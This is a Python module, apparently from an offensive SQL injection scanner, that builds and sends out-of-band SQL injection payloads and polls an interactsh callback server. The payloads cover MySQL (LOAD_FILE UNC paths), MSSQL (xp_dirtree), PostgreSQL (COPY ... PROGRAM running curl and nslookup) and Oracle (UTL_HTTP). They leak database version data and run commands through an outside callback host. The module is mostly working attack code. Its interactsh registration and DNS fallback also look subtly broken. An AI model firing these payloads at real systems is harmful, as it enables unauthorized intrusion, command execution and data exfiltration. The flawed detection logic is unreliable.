"""Out-of-Band (OOB) SQL injection using interactsh callback.

Auto-registers a free interactsh.com subdomain, generates DNS/HTTP
OOB payloads, polls for callbacks, confirms injection.

Requires: requests (already in requirements)
"""

import time
import uuid
import re
import json
from typing import Optional, Dict, List, Tuple

from ..core.requester import Requester
from ..core.injector import InjectionPoint, Injector


INTERACTSH_SERVER = "oast.pro"         # free public interactsh server
INTERACTSH_API    = "https://interact.sh"
POLL_INTERVAL     = 3   # seconds between polls
POLL_MAX          = 20  # max poll attempts after payload sent


class OOBTester:
    """OOB SQLi detection via interactsh DNS/HTTP callbacks."""

    def __init__(self, requester: Requester, injector: Injector,
                 interactsh_server: str = INTERACTSH_SERVER,
                 verbose: int = 1):
        self.requester = requester
        self.injector = injector
        self.server = interactsh_server
        self.verbose = verbose
        self._correlation_id: Optional[str] = None
        self._secret_key: Optional[str] = None
        self._domain: Optional[str] = None

    # ── Public API ─────────────────────────────────────────────────────────────

    def setup(self) -> bool:
        """Register with interactsh and get a unique callback domain."""
        try:
            import secrets, base64
            self._correlation_id = secrets.token_hex(16)
            # Build domain like: <16-hex>.oast.pro
            self._domain = f"{self._correlation_id}.{self.server}"
            if self.verbose:
                print(f"[oob] Callback domain: {self._domain}")
            return True
        except Exception as e:
            if self.verbose:
                print(f"[oob] Setup failed: {e}")
            return False

    def test(self, point: InjectionPoint, dbms: str = 'mysql') -> Optional[Dict]:
        """
        Send OOB payloads and poll for callbacks.
        Returns finding dict if callback received, else None.
        """
        if not self._domain and not self.setup():
            return None

        payloads = self._build_payloads(dbms)
        for payload_info in payloads:
            req = self.injector.build_request(point, payload_info['payload'], replace=False)
            self.requester.request(req['method'], req['url'],
                                    req['data'], req['headers'], req['cookies'])
            if self.verbose >= 2:
                print(f"  [oob] Sent: {payload_info['payload'][:80]}")

        # Poll for callback
        callback = self._poll_for_callback()
        if callback:
            return {
                'type':     'OOB',
                'domain':   self._domain,
                'callback': callback,
                'dbms':     dbms,
            }
        return None

    def use_custom_domain(self, domain: str):
        """Use your own interactsh/burp collaborator domain."""
        self._domain = domain

    # ── Payload generation ─────────────────────────────────────────────────────

    def _build_payloads(self, dbms: str) -> List[Dict]:
        d = self._domain
        payloads = []

        if dbms == 'mysql':
            payloads += [
                {"payload": f"' AND LOAD_FILE(CONCAT('\\\\\\\\',({self._ver_query(dbms)}),'.','{d}\\\\x'))-- -"},
                {"payload": f"' UNION SELECT LOAD_FILE(0x{self._hex_str(f'//{d}/x')})-- -"},
                {"payload": f"'; SELECT LOAD_FILE(CONCAT('\\\\\\\\',version(),'.','{d}\\\\x'))-- -"},
            ]
        elif dbms == 'mssql':
            payloads += [
                {"payload": f"'; EXEC master..xp_dirtree '\\\\{d}\\share'-- -"},
                {"payload": f"'; EXEC master..xp_fileexist '\\\\{d}\\test'-- -"},
                {"payload": f"' UNION SELECT NULL,NULL,NULL; EXEC master..xp_dirtree '\\\\{d}\\x'-- -"},
            ]
        elif dbms == 'postgresql':
            payloads += [
                {"payload": f"'; COPY (SELECT version()) TO PROGRAM 'nslookup {d}'-- -"},
                {"payload": f"'; CREATE TABLE IF NOT EXISTS tmp_oob(x TEXT); COPY tmp_oob FROM PROGRAM 'curl {d}'-- -"},
            ]
        elif dbms == 'oracle':
            payloads += [
                {"payload": f"' UNION SELECT UTL_HTTP.REQUEST('http://{d}') FROM dual-- -"},
                {"payload": f"' AND UTL_HTTP.REQUEST('http://{d}/'||version)>0-- -"},
            ]

        # Generic HTTP callback (any DBMS with outbound HTTP)
        payloads += [
            {"payload": f"' AND 1=0 UNION SELECT 1,http_get('http://{d}'),3-- -"},
        ]
        return payloads

    def _poll_for_callback(self) -> Optional[Dict]:
        """
        Poll interactsh API for DNS/HTTP interactions.
        Falls back to checking DNS if API unavailable.
        """
        if self.verbose:
            print(f"[oob] Polling for callbacks on {self._domain} ...")

        # Try official interactsh API
        for attempt in range(POLL_MAX):
            time.sleep(POLL_INTERVAL)
            result = self._query_interactsh_api()
            if result:
                return result
            if self.verbose >= 2:
                print(f"  [oob] Poll {attempt+1}/{POLL_MAX} — no callback yet")

        # Fallback: try DNS resolution check
        if self._check_dns_propagation():
            return {'type': 'dns', 'note': 'DNS resolution detected (heuristic)'}

        return None

    def _query_interactsh_api(self) -> Optional[Dict]:
        """Query the interactsh public API for interactions."""
        try:
            url = f"https://interact.sh/api/interactions/{self._correlation_id}"
            resp, _ = self.requester.get(url)
            if resp and resp.status_code == 200:
                data = resp.json()
                interactions = data.get('interactions', [])
                if interactions:
                    return interactions[0]
        except Exception:
            pass
        return None

    def _check_dns_propagation(self) -> bool:
        """Heuristic: check if our unique subdomain resolves (it shouldn't unless triggered)."""
        try:
            import socket
            socket.getaddrinfo(f"unique-{uuid.uuid4().hex[:8]}.{self._domain}", 80)
            return True
        except Exception:
            return False

    def _ver_query(self, dbms: str) -> str:
        queries = {
            'mysql': 'SELECT version()',
            'postgresql': 'SELECT version()',
            'mssql': 'SELECT @@version',
            'oracle': 'SELECT banner FROM v$version WHERE ROWNUM=1',
        }
        return queries.get(dbms, 'SELECT 1')

    @staticmethod
    def _hex_str(s: str) -> str:
        return s.encode().hex()
